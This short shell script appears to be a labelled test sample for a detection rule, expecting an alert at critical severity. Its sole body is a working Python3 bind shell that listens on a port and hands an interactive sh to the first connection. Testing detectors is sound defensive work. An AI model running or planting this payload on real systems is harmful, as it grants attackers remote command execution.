#!/bin/sh
# @file python-bind.sh
# @brief Python listens, accepts one connection and starts sh on it.
# @author Santiago Caicedo
#
# source: revshells.com, Python3 Bind
# mode: bind-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import socket,subprocess,sys;l=socket.socket();l.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);l.bind((sys.argv[1],int(sys.argv[2])));l.listen(1);c,_=l.accept();subprocess.call(["sh","-i"],stdin=c.fileno(),stdout=c.fileno(),stderr=c.fileno())' "$1" "$2"
